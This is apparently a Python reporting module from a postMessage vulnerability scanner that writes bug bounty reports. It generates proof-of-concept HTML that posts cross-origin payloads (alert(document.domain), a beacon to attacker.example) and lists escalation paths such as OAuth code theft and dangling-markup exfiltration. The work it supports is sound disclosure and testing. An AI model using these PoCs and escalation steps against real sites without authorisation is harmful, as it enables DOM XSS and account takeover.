"""
Reporting: machine-readable JSON, an analyst-facing Markdown report, and a
paste-ready submission draft per finding.

The Markdown deliberately reads like a bug bounty report, not a scanner dump:
every finding states what an attacker gets, how the message is delivered, the
exact payload, and what the fix is.
"""

from __future__ import annotations

import os
from dataclasses import dataclass, field

from . import analyzer as A
from . import payloads as P
from . import utils as U

SEV_ORDER = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}


@dataclass
class ScanResult:
    target: str = ""
    input_kind: str = "page"
    ctx: object = None
    assets: list = field(default_factory=list)
    listeners: list = field(default_factory=list)
    senders: list = field(default_factory=list)
    confirmations: dict = field(default_factory=dict)   # fid -> ConfirmReport
    poc_files: dict = field(default_factory=dict)       # fid -> [paths]
    runtime_listeners: list = field(default_factory=list)
    started: str = field(default_factory=U.now_iso)
    errors: list = field(default_factory=list)

    def sorted_listeners(self):
        return sorted(self.listeners,
                      key=lambda l: (SEV_ORDER.get(l.severity, 9), -l.score))

    def counts(self):
        c = {}
        for l in self.listeners:
            c[l.severity] = c.get(l.severity, 0) + 1
        for s in self.senders:
            c[s.severity] = c.get(s.severity, 0) + 1
        return c


# --------------------------------------------------------------------------

def to_json(scans) -> str:
    out = []
    for s in scans:
        ctx = s.ctx
        out.append({
            "target": s.target,
            "input_kind": s.input_kind,
            "started": s.started,
            "page": None if ctx is None else {
                "status": ctx.status, "final_url": ctx.final_url, "title": ctx.title,
                "x_frame_options": ctx.xfo, "csp_frame_ancestors": ctx.frame_ancestors,
                "csp_script_src": ctx.script_src, "csp_note": ctx.csp_note,
                "inline_js_allowed": ctx.inline_js, "eval_allowed": ctx.eval_allowed,
                "framable": ctx.framable, "framable_reason": ctx.framable_reason,
                "set_cookie_samesite": ctx.cookies_samesite,
            },
            "assets": [{"url": a.url, "kind": a.kind, "size": a.size,
                        "third_party": a.third_party, "sha1": a.sha1} for a in s.assets],
            "runtime_listeners": s.runtime_listeners,
            "findings": [_listener_json(l, s) for l in s.sorted_listeners()],
            "sender_issues": [_sender_json(x, s) for x in s.senders],
            "errors": s.errors,
        })
    return U.dump_json(out)


def _listener_json(l, scan) -> dict:
    conf = scan.confirmations.get(l.fid)
    return {
        "id": l.fid,
        # stable across redeploys (bundle hashes and line numbers move, the handler
        # body does not) - this is what --baseline diffs on
        "handler_key": A.body_key(l),
        "first_seen": getattr(l, "first_seen", ""),
        "is_new": getattr(l, "is_new", None),
        "severity": l.severity,
        "score": l.score,
        "confidence": l.confidence,
        "cvss31": {"score": l.cvss_score, "vector": l.cvss},
        "cwe": l.cwe,
        "title": finding_title(l, scan.target),
        "location": {"asset": l.asset_url, "line": l.line, "page": l.page_url,
                     "registration": l.kind, "third_party": l.third_party},
        "receiver": {"expression": l.receiver, "kind": l.receiver_kind,
                     "cross_origin_reachable": l.reachable,
                     "body_resolved_by_reference": l.body_resolved,
                     "body_verified_as_handler": l.body_confident},
        "origin_validation": {
            "verdict": l.origin_verdict,
            "checks": [{"method": c.method, "evidence": c.evidence, "allowed": c.allowed,
                        "weakness": c.weakness, "bypass": c.bypass, "enforced": c.enforced}
                       for c in l.origin_checks],
            "source_checks": [{"method": c.method, "evidence": c.evidence,
                               "weakness": c.weakness, "bypass": c.bypass}
                              for c in l.source_checks],
            "uses_isTrusted": l.uses_istrusted,
            "opener_gated": l.opener_gated,
            # "framed" / "top" when the registration itself is behind a framing
            # guard, and why no delivery reaches it on this page
            "frame_gate": l.frame_gate,
            "delivery_blocked": l.delivery_blocked,
            "origin_reused_as_data": l.origin_reused,
            "predictable_token": l.random_tokens,
        },
        "message_shape": {
            "data_kind": l.shape.data_kind, "delimiter": l.shape.delimiter,
            "required": l.shape.required, "switch_values": l.shape.switch_values,
            "properties": l.shape.properties, "properties_reaching_sink": l.shape.sink_keys,
            "sink_paths": l.shape.sink_paths,
            "notes": l.shape.notes,
        },
        "sinks": [{"name": s.name, "category": s.category, "tainted": s.tainted,
                   "taint_via": s.taint_via, "evidence": s.evidence,
                   "dispatch_methods": s.dispatch_keys} for s in l.sinks],
        "exploit_paths": l.exploit_paths,
        # false when nothing could be demonstrated: unreachable receiver, or
        # reachable but with no sink and no reuse of event.origin
        "demonstrable": l.demonstrable,
        "csp_blocks_inline_execution": l.csp_blocks_inline,
        "csp_blocks_eval": l.csp_blocks_eval,
        "poc_files": [os.path.basename(p) for p in scan.poc_files.get(l.fid, [])],
        "handler": l.body_pretty[:20000],
        "analysis_notes": l.notes,
        "confirmation": None if conf is None else {
            "verdict": conf.verdict,
            "delivery": conf.delivery,
            "error": conf.error,
            "note": conf.note,
            # every payload that produced a signal, each with its own verdict -
            # a payload that only reached a sink sits in this list too, and must
            # be readable as exactly that rather than as a confirmation
            "confirmed_payloads": [{"label": r.label, "verdict": r.verdict,
                                    "payload": r.payload,
                                    "signals": [{"kind": s.kind, "detail": s.detail}
                                                for s in r.signals]}
                                   for r in conf.results if r.verdict != "NO-SIGNAL"],
            "messages_sent": len(conf.results),
        },
    }


def _sender_json(x, scan) -> dict:
    return {
        "id": x.fid, "severity": x.severity, "score": x.score,
        "is_new": x.is_new,
        "cvss31": {"score": x.cvss_score, "vector": x.cvss},
        "cwe": "CWE-201",
        "title": f"Sensitive postMessage sent with wildcard targetOrigin on {U.host_of(scan.target)}"
                 if x.sensitive_hints else
                 f"postMessage sent with wildcard targetOrigin on {U.host_of(scan.target)}",
        "location": {"asset": x.asset_url, "line": x.line, "page": x.page_url},
        "evidence": x.evidence,
        "sensitive_hints": x.sensitive_hints,
        "notes": x.notes,
        "poc_files": [os.path.basename(p) for p in scan.poc_files.get(x.fid, [])],
    }


# --------------------------------------------------------------------------

_RECEIVER_LABEL = {
    "service-worker": "a ServiceWorkerContainer",
    "websocket": "a WebSocket",
    "worker": "a Worker",
    "message-port": "a MessagePort",
    "broadcast-channel": "a BroadcastChannel",
    "event-source": "an EventSource",
    "rtc-datachannel": "an RTCDataChannel",
    "extension-runtime": "an extension runtime port",
    "node-ipc": "a Node IPC channel",
}


def _framing_reason(scan) -> str:
    ctx = getattr(scan, "ctx", None)
    return getattr(ctx, "framable_reason", "") or "framing refused"


def _reach_block(l) -> str:
    label = _RECEIVER_LABEL.get(l.receiver_kind, f"a {l.receiver_kind}")
    out = [f"The handler is registered on `{l.receiver}` - {label}, not a window.",
           ""]
    if l.reach_note:
        out += [f"- {l.reach_note}", ""]
    out += ["`window.postMessage()` from another origin never reaches this listener, so "
            "the missing `event.origin` check is not a security boundary here. Submitting "
            "it would be an informative/N-A.", ""]
    return "\n".join(out)


def finding_title(l, target: str) -> str:
    host = U.host_of(target) or "target"
    if l.delivery_blocked == "frame-gated":
        return (f"`message` handler on {host} registered only inside a frame, and the "
                f"page refuses framing (informational)")
    if l.reachable is False:
        label = _RECEIVER_LABEL.get(l.receiver_kind, f"a {l.receiver_kind}")
        return (f"`message` listener on {label} in {host} - not cross-origin "
                f"reachable (informational)")
    sink = l.primary_sink
    origin = {
        "NONE": "missing origin validation",
        "WEAK": "weak origin validation",
        "NULL-ORIGIN": "null-origin comparison bypass",
        "SOURCE-ONLY": "source-only validation",
        "STRICT": "origin-allowlisted handler",
    }.get(l.origin_verdict, "origin validation flaw")
    if not sink:
        return f"postMessage handler on {host} accepts cross-origin messages ({origin})"
    kind = {
        "js-exec": "DOM XSS (script execution)",
        "html-injection": "DOM XSS (HTML injection)",
        "proto-pollution": "client-side prototype pollution",
        "dynamic-dispatch": "arbitrary internal method invocation",
        "navigation": "attacker-controlled navigation",
        "storage": "attacker-controlled client-side state",
        "network": "attacker-steered client-side request",
        "relay": "message relay abuse",
    }.get(sink.category, sink.category)
    if sink.category == "dynamic-dispatch" and sink.dispatch_keys:
        kind = (f"cross-origin invocation of {len(sink.dispatch_keys)} internal method(s) "
                f"({', '.join(sink.dispatch_keys[:4])}"
                f"{', …' if len(sink.dispatch_keys) > 4 else ''})")
    if l.proven_verdict == "CONFIRMED-INJECTION" and sink.category in ("html-injection",
                                                                      "js-exec"):
        # the browser watched this one: markup parsed, script did not run. A
        # title of "DOM XSS" over that evidence is the over-claim the whole
        # verdict split exists to prevent - and it survived the split, because
        # the title read the sink category and never the verdict.
        kind = ("cross-origin HTML injection (CSP blocks inline execution)"
                if l.csp_blocks_inline
                else "cross-origin HTML injection (script execution not proven)")
    elif l.proven_verdict == "CONFIRMED-REQUEST":
        kind = "attacker-controlled request from the target origin"
    elif l.csp_blocks_inline and sink.category in ("html-injection", "js-exec"):
        kind = "cross-origin HTML injection (CSP blocks inline execution)"
    elif l.csp_blocks_eval:
        kind = "attacker-controlled data reaching eval() (CSP blocks execution)"
    return f"{kind} via postMessage on {host} ({origin}, sink: {sink.name})"


def _impact(l) -> str:
    sink = l.primary_sink
    cat = sink.category if sink else ""
    if l.delivery_blocked == "frame-gated":
        return ("None on this page. The handler is registered only when the document "
                "runs inside a frame, and this document refuses to be framed, so no "
                "window an attacker can open ever has the listener attached. It becomes "
                "a finding only on a path of this host that allows framing - check for "
                "one before dismissing it entirely.")
    if l.reachable is False:
        return ("None from another origin. The listener is not attached to a window, so "
                "there is no cross-origin sender to validate. It would only matter to an "
                "attacker who already executes in this origin - at which point the "
                "handler is not the bug.")
    if l.reachable is None:
        return ("Unproven. The receiver could not be shown to be a window; confirm with "
                "the DevTools tracker that a cross-origin postMessage reaches this "
                "handler before writing any of the impact below into a report.\n\n"
                + _impact_if_reachable(l, sink, cat))
    return _impact_if_reachable(l, sink, cat)


def _impact_if_reachable(l, sink, cat) -> str:
    if l.proven_verdict == "CONFIRMED-REQUEST":
        return ("A cross-origin page can make the victim's browser issue a request of the "
                "attacker's choosing from the target's origin - the browser observed the "
                "request leave. The response is not readable across the origin boundary, "
                "so this is not data theft on its own: its value is where the request "
                "goes (an internal or same-origin endpoint reached with the victim's "
                "cookies) or what the URL later becomes (a script/iframe source, a stored "
                "value another page loads). Report what the sink does with it.")
    if l.proven_verdict == "CONFIRMED-INJECTION" and cat in ("js-exec", "html-injection") \
            and not l.csp_blocks_inline:
        # measured, not assumed: the browser parsed the markup and did not run the
        # handler in it. Why is a separate question from what - and the blanket
        # "can execute JavaScript in the target's origin" below answers neither.
        return ("A cross-origin page can inject arbitrary HTML into this origin's DOM: the "
                "browser parsed the injected markup and loaded an attacker-controlled "
                "resource out of it. The injected event handler did **not** execute in "
                "this run, so script execution is not proven - do not report it as DOM "
                "XSS without reproducing execution by hand. What is proven already "
                "supports dangling-markup exfiltration of the surrounding DOM, "
                "form-action hijacking of credentials typed into the page, `<base>` "
                "hijacking of relative URLs and CSS-based exfiltration; find the context "
                "the markup lands in to see whether execution is reachable too.")
    if l.csp_blocks_eval:
        return ("A cross-origin page controls a string that reaches `eval()` in this "
                "origin. The page's CSP has no 'unsafe-eval', so the call throws today "
                "rather than executing - but the data flow is the bug: any relaxation of "
                "the policy, any 'unsafe-eval' added for a library, or any other sink "
                "reachable from the same message turns it into script execution. Report "
                "the reachable sink and state the CSP dependency explicitly.")
    if l.csp_blocks_inline and cat in ("js-exec", "html-injection"):
        return ("A cross-origin page can inject arbitrary HTML into this origin's DOM. "
                f"The page's CSP ({l.csp_note or 'nonce/hash based script-src'}) stops an "
                "injected event handler from executing, so this is not script execution "
                "as it stands - but the markup is parsed, which is enough for dangling-"
                "markup exfiltration of the surrounding DOM, form-action hijacking of "
                "credentials typed into the page, `<base>` hijacking of every relative "
                "URL, and CSS-based data exfiltration. It also becomes full DOM XSS the "
                "moment a CSP bypass exists on the origin (a JSONP or callback endpoint "
                "on an allow-listed host, or a script-src source you control).")
    if cat in ("js-exec", "html-injection"):
        return ("Any page the victim visits can execute JavaScript in the target's origin. "
                "That means reading and acting on the victim's authenticated session: "
                "session/CSRF tokens, profile and account data, and any state-changing "
                "request the application allows - the usual path to account takeover. "
                "No interaction beyond visiting the attacker page is required.")
    if cat == "proto-pollution":
        return ("A cross-origin page can write to Object.prototype inside the target's "
                "origin. Polluted properties are read all over an application - "
                "sanitiser configuration, template options, URL builders - so this is "
                "routinely escalated to DOM XSS or to a logic bypass in the same origin.")
    if cat == "dynamic-dispatch":
        keys = sink.dispatch_keys if sink else []
        if keys:
            return (f"A cross-origin page can call the {len(keys)} method(s) this "
                    f"dispatch map exposes - `{'`, `'.join(keys[:10])}`"
                    f"{' and more' if len(keys) > 10 else ''} - with attacker-chosen "
                    f"arguments. The map is a literal in this bundle, so the surface is "
                    f"those methods and nothing else: read them before claiming impact. "
                    f"Whether this is reportable depends entirely on what they do; an "
                    f"embed SDK exposing UI configuration to its own parent frame is "
                    f"design, not a bug.")
        return ("A cross-origin page can invoke internal application methods with "
                "attacker-chosen arguments, reaching functionality that was never meant "
                "to be exposed to other origins.")
    if cat == "navigation":
        return ("A cross-origin page can steer the victim's navigation, including "
                "javascript: and data: URIs where the browser still allows them, and "
                "open-redirect chains that leak OAuth codes or tokens through the "
                "Referer/redirect flow.")
    if cat == "storage":
        return ("A cross-origin page can write persistent client-side state in the "
                "target's origin. Where that state later drives a URL, a script load or "
                "a trust decision, it converts into code execution on every later visit.")
    if cat == "network":
        return ("A cross-origin page can make the victim's browser issue authenticated "
                "requests of the attacker's choosing from the target's origin.")
    return ("A cross-origin page can drive this handler. On its own the impact is "
            "limited; chain it with a sink reachable from the same message to make it "
            "reportable.")


def _escalation(l) -> str:
    """Where this finding usually goes next - the part that moves severity."""
    sink = l.primary_sink
    cat = sink.category if sink else ""
    lines = []
    # An escalation path is written in the indicative ("script execution in this
    # origin can read ...") and reads as impact, so it obeys the same ceiling as
    # the impact section: the browser proved markup was parsed and watched the
    # injected handler not run, and the OAuth/session paths below all start from
    # execution. They belong under the CSP-blocked heading instead.
    injection_only = l.proven_verdict == "CONFIRMED-INJECTION"
    if cat in ("js-exec", "html-injection") and not l.csp_blocks_inline \
            and not injection_only:
        lines += [
            "- **Account takeover via OAuth**: script execution in this origin can read "
            "`location.href` and `document.referrer` of the authenticated page, which is "
            "where OAuth `code`/`state` and one-time login tokens live during a login "
            "flow. Frame or pop the OAuth callback and exfiltrate the code.",
            "- **Session-scoped API abuse**: same-origin `fetch(..., {credentials: "
            "'same-origin'})` reaches every authenticated endpoint, including CSRF-token "
            "protected ones (the token is readable from the DOM).",
            "- **Persistence**: if the application caches anything script-controlled in "
            "`localStorage`/`IndexedDB` and reads it back on load, the XSS can be made to "
            "survive the initial page view.",
        ]
    if injection_only and not l.csp_blocks_inline:
        lines += [
            "- **Reach execution**: the browser parsed the injected markup and the handler "
            "inside it did not run, and no CSP on this page explains why. Find the parse "
            "context (an attribute? a `<template>`? a value the page escapes on the way "
            "in?) and a payload that executes in it before reporting this as DOM XSS.",
        ]
    if cat in ("js-exec", "html-injection") and (l.csp_blocks_inline or injection_only):
        lines += [
            "- **CSP bypass hunt**: look for a JSONP or callback endpoint on any host in "
            "`script-src`, an uploaded-file origin, or `strict-dynamic` reachable through "
            "an existing loader - any of them turns this into full DOM XSS.",
            "- **Markup-only impact**: dangling-markup exfiltration of the surrounding DOM, "
            "form-action hijacking of credentials typed into the page, and `<base>` "
            "hijacking of every relative URL on it.",
        ]
    if cat == "proto-pollution":
        lines += [
            "- **Pollution to XSS**: hunt gadgets in the libraries already on the page "
            "(jQuery `$.extend`/`html()`, lodash `merge`, template options, sanitiser "
            "configuration, `srcdoc`/`src` defaults) - one polluted property usually "
            "converts this into script execution in the same origin.",
            "- **Logic bypass**: polluted flags such as `isAdmin`, `debug` or feature "
            "toggles are read all over client-side code and are checked without "
            "`hasOwnProperty`.",
        ]
    if cat == "dynamic-dispatch" and sink.dispatch_keys:
        lines += [
            f"- **Read the {len(sink.dispatch_keys)} exposed method(s)** — "
            f"`{'`, `'.join(sink.dispatch_keys[:10])}` — and follow their arguments. The "
            f"finding is only as good as the worst of them; if they all configure UI "
            f"state for a parent frame, this is the embed contract working as designed.",
        ]
    elif cat == "dynamic-dispatch":
        lines += [
            "- **Reach the dangerous method**: enumerate the object's own methods and "
            "prototype chain (`constructor`, `apply`, framework internals) - one of them "
            "usually writes HTML, navigates or persists state.",
        ]
    if cat == "navigation":
        lines += [
            "- **OAuth code theft**: an attacker-steered redirect inside an OAuth flow "
            "leaks `code`/`state` through the redirect chain - report it against the "
            "login flow rather than as a bare open redirect.",
            "- **javascript: URI**: where the browser and CSP still allow it, this is "
            "direct script execution rather than a redirect.",
        ]
    if l.origin_reused:
        lines += [
            "- **Origin-derived script loading**: the handler reuses `event.origin` as "
            "data. Persist an attacker origin there and the application will later build "
            "URLs (script `src`, API base) from it - a stored, cross-visit XSS on every "
            "later page load.",
        ]
    if l.origin_verdict == "STRICT":
        lines += [
            "- **Partner-origin bridge**: the allowlist is only as strong as the listed "
            "origins. An XSS or an echo/relay endpoint on one of them lets an attacker "
            "send allowed messages from a trusted origin straight into this handler.",
        ]
    if not lines:
        return ""
    return "### Escalation paths\n\n" + "\n".join(lines) + "\n"


def _remediation(l) -> str:
    lines = [
        "1. Validate the sender before touching the data:",
        "",
        "       window.addEventListener('message', (event) => {",
        "         if (event.origin !== 'https://expected.example.com') return;",
        "         if (event.source !== expectedWindow) return;   // where applicable",
        "         // ... only now use event.data",
        "       });",
        "",
        "   Compare the full origin with `!==`. Do not use indexOf/search/match/"
        "startsWith/endsWith/includes on the origin, and do not compare against "
        "`window.origin` (both sides become the string \"null\" in a sandboxed frame).",
        "2. Do not treat `event.isTrusted` as authorisation - it only says the browser "
        "dispatched the event, not who sent it.",
        "3. Validate the message shape (expected keys, types and value sets) before use.",
        "4. Keep message data away from HTML/JS sinks: prefer textContent, and where HTML "
        "is genuinely required, sanitise with a maintained sanitiser before insertion.",
        "5. Send sensitive messages with an exact `targetOrigin`, never `'*'`.",
    ]
    if l.origin_verdict == "STRICT":
        lines.append("6. Remember an allowlisted origin is not a boundary: any XSS or open "
                     "relay on a listed partner origin reaches this handler. Keep the "
                     "message surface small and validate payloads even from partners.")
    return "\n".join(lines)


def _repro_snippet(l, target: str, msgs, winning_label: str = "") -> str:
    """Reproduction always shows the payload that actually worked, when one did.

    Everything is built in script rather than in HTML attributes on purpose: a
    payload routinely contains both quote characters, and one pasted into an
    `onload='...'` attribute breaks the page it is supposed to prove a bug on.
    P.data_expression handles the two ways a payload can be destroyed on the way
    in - a `__proto__` key in an object literal, and a payload that closes the
    script block it sits in.
    """
    if not msgs:
        return ""
    m = msgs[0]
    if winning_label:
        m = next((x for x in msgs if x.label == winning_label), m)
    data = P.data_expression(m.value, m.wire, "alert(document.domain)",
                             "https://attacker.example/pmhunter")
    t = U.js_str(target)
    if l.origin_verdict == "NULL-ORIGIN":
        return ("<!-- A sandboxed iframe has an opaque origin, so inside it both sides of\n"
                "     an `event.origin === window.origin` check are the string \"null\".\n"
                "     The popup it opens inherits the sandbox, so the message must be sent\n"
                "     from that frame - not from this page. -->\n"
                "<script>\n"
                "  const TARGET = %s, DATA = %s;\n"
                "  const esc = (v) => JSON.stringify(v).split('<').join('\\\\u003c');\n"
                "  const f = document.createElement('iframe');\n"
                "  f.sandbox = 'allow-scripts allow-popups';\n"
                "  f.srcdoc = '<scr' + 'ipt>var w = open(' + esc(TARGET) + ');' +\n"
                "             'setTimeout(function () { w.postMessage(' + esc(DATA) +\n"
                "             ', \"*\") }, 2000);</scr' + 'ipt>';\n"
                "  document.body.appendChild(f);\n"
                "</script>" % (t, data))
    if "iframe" in l.exploit_paths:
        return ("<script>\n"
                "  const f = document.createElement('iframe');\n"
                "  f.src = %s;\n"
                "  f.onload = () => f.contentWindow.postMessage(%s, '*');\n"
                "  document.body.appendChild(f);\n"
                "</script>" % (t, data))
    return ("<script>\n"
            "  // framing is blocked on this target, so deliver through a popup\n"
            "  const w = window.open(%s);\n"
            "  setTimeout(() => w.postMessage(%s, '*'), 2500);\n"
            "</script>" % (t, data))


def _repro_outcome(l, target: str) -> str:
    """What step 2 of the reproduction may promise.

    The step used to read "the payload executes in the <origin> origin" for every
    finding, including the ones the browser had just graded as markup injection
    or as a request - so the confirmation paragraph said execution was not
    proven and the steps below it said it executes. The observed verdict is the
    ceiling here too.
    """
    origin = U.origin_of(target)
    return {
        "CONFIRMED-INJECTION":
            f"The handler writes the payload into the {origin} DOM: the markup is "
            f"parsed and the attacker-controlled resource in it is loaded. The "
            f"injected script does not run (see above) - the injection is the bug.",
        "CONFIRMED-REQUEST":
            f"The handler passes the URL to its sink and the browser requests it "
            f"from the {origin} origin. Nothing is injected and no script runs.",
        "CONFIRMED-REDIRECT":
            f"The handler navigates the victim to the URL the message carried, off "
            f"the {origin} origin.",
    }.get(l.proven_verdict,
          f"The handler processes the message and the payload executes in the "
          f"{origin} origin.")


def submission_draft(l, scan) -> str:
    """A paste-ready report body (H1/Bugcrowd/Intigriti style)."""
    from . import payloads as _P
    conf = scan.confirmations.get(l.fid)
    winning = conf.evidence[0].label if (conf and conf.evidence) else ""
    # widen the matrix when a specific payload is known to have worked, so the
    # reproduction step can show that exact message
    msgs = _P.build_messages(l, max_messages=60 if winning else 6)
    target = scan.ctx.final_url if scan.ctx and scan.ctx.final_url else scan.target
    confirmed = ""
    if conf and conf.verdict == "NOT-CONFIRMED" and conf.note:
        confirmed = "\n**Automated confirmation did not fire.** " + conf.note + "\n"
    if conf and conf.verdict != "NOT-CONFIRMED" and conf.evidence:
        best = conf.evidence[0]
        signals = ", ".join(f"{s.kind}({s.detail})" for s in best.signals[:4])
        if conf.verdict == "CONFIRMED-INJECTION":
            # why the injected handler did not run is only knowable when the page's
            # policy was actually measured. Naming a CSP unconditionally told a
            # programme their policy stopped the payload on pages that send no
            # policy at all.
            why = (f"script execution is blocked by the page CSP ({l.csp_note})"
                   if l.csp_blocks_inline and l.csp_note else
                   "script execution is blocked by the page CSP" if l.csp_blocks_inline
                   else "script execution was not observed")
            confirmed = (f"\nConfirmed in Chromium ({conf.delivery} delivery): payload "
                         f"`{best.label}` was parsed as markup by the target origin, which "
                         f"then loaded an attacker-controlled resource out of it ({signals}). "
                         f"Markup injection is proven; {why}.\n")
        elif conf.verdict == "CONFIRMED-REQUEST":
            confirmed = (f"\nConfirmed in Chromium ({conf.delivery} delivery): payload "
                         f"`{best.label}` made the target origin request a URL carried in "
                         f"the message ({signals}). The handler passes attacker-controlled "
                         f"data to a sink that fetches or opens it. Nothing was injected as "
                         f"markup and no script ran - neither is claimed here.\n")
        elif conf.verdict == "CONFIRMED-REDIRECT":
            confirmed = (f"\nConfirmed in Chromium ({conf.delivery} delivery): payload "
                         f"`{best.label}` navigated the target away from its own origin to "
                         f"a URL carried in the message ({signals}). The redirect is proven; "
                         f"script execution is not.\n")
        elif conf.verdict == "REACHED-SINK":
            # not a confirmation, and it used to be written up as one: "Confirmed
            # in Chromium: payload X produced sink(...)" about the one verdict
            # that exists to say the payload arrived and nothing happened
            confirmed = (f"\n**Not confirmed.** The payload reached the sink in Chromium "
                         f"({conf.delivery} delivery): `{best.label}` -> {signals}. The "
                         f"data flow is real and the browser saw it arrive, but nothing "
                         f"executed, nothing was injected and nothing was requested - "
                         f"reproduce impact by hand before reporting this.\n")
        else:
            confirmed = (f"\nConfirmed in Chromium ({conf.delivery} delivery): payload "
                         f"`{best.label}` produced {signals}.\n")
    poc_files = ", ".join(os.path.basename(p) for p in scan.poc_files.get(l.fid, []))
    if l.reachable is False:
        summary = (f"`{l.asset_url.split('/')[-1]}` registers a `message` handler "
                   f"({l.kind}) on `{l.receiver}`. It is **not a window**, so no "
                   f"cross-origin page can post to it and the absent origin check is "
                   f"not a boundary. Recorded so the same handler is not re-triaged "
                   f"on the next scan.")
        repro = ("### Why this is not reportable\n\n"
                 + _reach_block(l) +
                 "\nNo PoC is generated: there is no cross-origin delivery for this "
                 "receiver.\n")
    elif l.delivery_blocked == "frame-gated":
        summary = (f"`{l.asset_url.split('/')[-1]}` registers a `message` handler "
                   f"({l.kind}) only when the document is framed - the registration sits "
                   f"behind a `top === window` guard that returns first. "
                   f"{U.host_of(target)} sends framing-refusal headers, so the frame that "
                   f"would create this listener cannot be opened.")
        repro = ("### Why this is not reportable\n\n"
                 "Two conditions have to hold at once and they exclude each other here:\n\n"
                 "- **Framed**, or the handler is never registered (the guard returns "
                 "before `addEventListener`).\n"
                 f"- **Framable**, which this page is not "
                 f"({_framing_reason(scan)}).\n\n"
                 "A popup runs the top-level path, where the registration does not "
                 "happen, so popup delivery cannot reach it either - which is why the "
                 "automated confirmation finds nothing. No PoC is generated.\n\n"
                 "Worth one check before dropping it: the same bundle usually ships on "
                 "an embed/booking path that *is* meant to be framed. If such a path on "
                 "this host serves this handler, re-run the scan against that URL - "
                 "there the finding is live.\n")
    elif not l.demonstrable:
        summary = (f"`{l.asset_url.split('/')[-1]}` registers a `message` event handler "
                   f"({l.kind}) that accepts messages from any origin "
                   f"({_origin_sentence(l)}), but the data it accepts never reaches a "
                   f"dangerous sink in this handler. That is reachability, not impact.")
        repro = ("### Why this is not reportable on its own\n\n"
                 "The handler takes attacker-controlled data and does nothing dangerous "
                 "with it: no HTML/JS sink, no navigation, no storage write, no request, "
                 "and `event.origin` is not reused as data. Submitted alone this is an "
                 "informative.\n\n"
                 "No PoC page is generated - there would be nothing for it to show. To "
                 "turn this into a finding, do one of:\n\n"
                 "1. Follow the values the handler writes (`window.*`, module state, a "
                 "framework store) to a sink somewhere else in the bundle.\n"
                 "2. Watch it at runtime with `pm-tracker.js` - a sink reached through a "
                 "callback or a minified helper does not always survive static analysis.\n"
                 "3. Chain it: state set here that a later page load or another handler "
                 "trusts is the usual path from this to a real bug.\n\n"
                 + (f"The message shape below is what the handler accepts, so it is a "
                    f"ready starting point for that hunt.\n\n"
                    f"```javascript\n{_repro_snippet(l, target, msgs, winning)}\n```\n"
                    if msgs else ""))
    else:
        summary = (f"`{l.asset_url.split('/')[-1]}` registers a `message` event handler\n"
                   f"({l.kind}) whose validation is insufficient: {_origin_sentence(l)}\n"
                   f"The message data then reaches {_sink_sentence(l)}.")
        repro = f"""### Steps to reproduce

1. Save the following as `poc.html` on any origin you control and open it while
   logged in to {U.host_of(target)}:

```html
{_repro_snippet(l, target, msgs, winning)}
```

2. {_repro_outcome(l, target)}

Generated PoC files: {poc_files or 'n/a'}
"""
    return f"""## {finding_title(l, target)}

**Severity:** {l.severity} (CVSS 3.1 {l.cvss_score} - `{l.cvss}`)
**Weakness:** {l.cwe} - {l.cwe_title}
**Affected:** {target}
**{'Handler code' if not l.demonstrable else 'Vulnerable code'}:** {l.asset_url} (line {l.line})
**Registered on:** `{l.receiver}` ({l.receiver_kind}{'' if l.reachable is True else ', not proven cross-origin reachable' if l.reachable is None else ', NOT cross-origin reachable'})

### Summary

{summary}
{confirmed}
{repro}

### {'Handler' if not l.demonstrable else 'Vulnerable handler'}

```javascript
{l.body_pretty[:2500]}
```

### Why the current validation does not hold

{_checks_block(l)}

### Impact

{_impact(l)}

{_escalation(l)}
### Remediation

{_remediation(l)}

### References

- HackTricks - PostMessage Vulnerabilities
- MDN - Window.postMessage() / Event.isTrusted
- OWASP HTML5 Security Cheat Sheet - Web Messaging
"""


def _origin_sentence(l) -> str:
    if l.origin_verdict == "NONE":
        return ("the handler never checks `event.origin`, so any origin can post to it "
                "(directly, from an iframe or from a popup).")
    if l.origin_verdict == "NULL-ORIGIN":
        return ("it compares `event.origin` against `window.origin`, which both evaluate to "
                'the string "null" when the message is sent from a sandboxed, opaque-origin '
                "document - so the comparison passes for an attacker.")
    parts = [f"`{c.method}` - {c.weakness}" for c in l.origin_checks if c.weakness]
    if parts:
        return "the origin check is bypassable (" + "; ".join(parts[:3]) + ")."
    return ("the origin check is strict, so exploitation requires a foothold on one of the "
            "allowlisted origins (XSS or a postMessage relay there).")


def _sink_sentence(l) -> str:
    s = l.primary_sink
    if not s:
        return "application state without an obviously dangerous sink"
    return f"`{s.name}` ({s.category}) without sanitisation"


def _checks_block(l) -> str:
    out = []
    for c in l.origin_checks + l.source_checks:
        out.append(f"- **{c.method}** - `{c.evidence}`")
        if c.weakness:
            out.append(f"  - Weakness: {c.weakness}")
        if c.bypass:
            out.append(f"  - Bypass: {c.bypass}")
    if l.uses_istrusted:
        out.append("- **event.isTrusted** is used as if it authorised the sender. It only "
                   "indicates the event was dispatched by the browser rather than by "
                   "`dispatchEvent()`; a real `postMessage` from an attacker page is "
                   "trusted by that definition.")
    if l.origin_reused:
        out.append(f"- **event.origin is reused as data** - {l.origin_reused}. An attacker "
                   "origin persisted here can later be used to build script URLs or API "
                   "endpoints.")
    if l.random_tokens:
        out.append(f"- **Predictable token** - `{l.random_tokens}`. `Math.random()` is not a "
                   "CSPRNG; V8's state can be recovered from a handful of observed outputs.")
    return "\n".join(out) or "- (no validation found)"


# --------------------------------------------------------------------------

def to_markdown(scans, tool_version: str = "1.0.0") -> str:
    total = {}
    for s in scans:
        for k, v in s.counts().items():
            total[k] = total.get(k, 0) + v
    lines = [
        "# pmhunter - postMessage security assessment",
        "",
        f"- Generated: {U.now_iso()}",
        f"- Tool: pmhunter {tool_version}",
        f"- Targets scanned: {len(scans)}",
        "- Findings: " + (", ".join(f"{k} {v}" for k, v in
                                    sorted(total.items(), key=lambda kv: SEV_ORDER.get(kv[0], 9)))
                          or "none"),
        "",
        "## Summary",
        "",
        "| Severity | Confirmed | ID | Finding | Location |",
        "|---|---|---|---|---|",
    ]
    for s in scans:
        for l in s.sorted_listeners():
            conf = s.confirmations.get(l.fid)
            cstate = conf.verdict if conf else "not tested"
            lines.append("| %s | %s | `%s` | %s | %s:%d |" % (
                l.severity, cstate, l.fid, finding_title(l, s.target).replace("|", "/"),
                U.clamp(l.asset_url, 60), l.line))
        for x in s.senders:
            lines.append("| %s | %s | `%s` | %s | %s:%d |" % (
                x.severity, "not tested", x.fid,
                "postMessage sent with wildcard targetOrigin"
